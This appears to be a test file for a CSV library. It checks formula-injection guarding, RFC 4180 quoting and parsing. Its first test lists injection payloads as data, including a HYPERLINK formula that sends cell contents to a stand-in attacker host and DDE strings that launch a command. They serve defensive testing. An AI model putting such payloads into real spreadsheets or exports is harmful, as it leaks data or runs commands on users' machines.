import { describe, expect, it } from "vitest";
import { csvCell, csvLine, guardCsvFormula, isCsvFormula, parseCsv, unguardCsvFormula } from "../src/files/csv.ts";

describe("formula injection (CSV injection)", () => {
  it("neutralises every payload a spreadsheet would run, whatever leads it", () => {
    for (const payload of [
      "=HYPERLINK(\"https://evil.example/?\"&A1,\"click\")",
      "+cmd|' /C calc'!A0",
      "-2+3+cmd|' /C calc'!A0",
      "@SUM(1+1)*cmd|' /C calc'!A0",
      "\t=1+1",
      "\r=1+1",
      "-1+1",
      "+A1",
      "- follow up",
      "+1 (212) 555-0132 ext=1",
      "=1+1",
    ]) {
      expect(isCsvFormula(payload), payload).toBe(true);
      expect(csvCell(payload).replace(/^"/, ""), payload).toMatch(/^'/);
    }
  });

  it("leaves a plain number alone: a phone or a signed amount has no letter, so no call, reference or DDE", () => {
    for (const number of ["+971501234567", "+971 50 123 4567", "+1 (212) 555-0132", "-12.5", "-", "+44-20-7946-0958"]) {
      expect(isCsvFormula(number), number).toBe(false);
      expect(csvCell(number)).toBe(number);
    }
    expect(csvCell(-5)).toBe("-5");
  });

  it("text that merely contains a leader somewhere else is not touched", () => {
    expect(csvCell("a=b")).toBe("a=b");
    expect(csvCell("'tis")).toBe("'tis");
  });

  it("an export read back loses exactly the guard it gained, and nothing a person typed", () => {
    for (const value of ["=1+1", "@Home", "- follow up", "\tx", "plain", "'tis", "+971501234567"]) {
      expect(unguardCsvFormula(guardCsvFormula(value))).toBe(value);
    }
    expect(unguardCsvFormula("'tis")).toBe("'tis");
  });
});

describe("csvCell / csvLine", () => {
  it("quotes only what RFC 4180 needs, doubling quotes; or every cell when asked", () => {
    expect(csvCell("plain")).toBe("plain");
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell("a,b")).toBe('"a,b"');
    expect(csvCell("two\nlines")).toBe('"two\nlines"');
    expect(csvCell("a;b", { delimiter: ";" })).toBe('"a;b"');
    expect(csvCell("plain", { quote: "always" })).toBe('"plain"');
    expect(csvCell("=1", { quote: "always" })).toBe("\"'=1\"");
  });
});

describe("parseCsv", () => {
  it("reads quoted fields holding the delimiter, doubled quotes and line breaks, over CRLF, LF or CR", () => {
    expect(parseCsv('a,"b,c","say ""hi""","two\r\nlines"\r\nd,e,f,g\nh,i,j,k\rl')).toEqual([
      ["a", "b,c", 'say "hi"', "two\r\nlines"],
      ["d", "e", "f", "g"],
      ["h", "i", "j", "k"],
      ["l"],
    ]);
  });

  it("row swallowing: a stray quote mid-cell is a literal, not the start of a quoted field", () => {
    expect(parseCsv('Alice,Needs 6" clearance\nBob,Follow up\nCarol,Sent')).toEqual([
      ["Alice", 'Needs 6" clearance'],
      ["Bob", "Follow up"],
      ["Carol", "Sent"],
    ]);
  });

  it("round-trips whatever csvLine wrote, guard aside", () => {
    const row = ["x,y", 'q"q', "multi\nline", "=SUM(A1)", "+971501234567"];
    expect(parseCsv(csvLine(row))[0]!.map(unguardCsvFormula)).toEqual(row);
  });
});
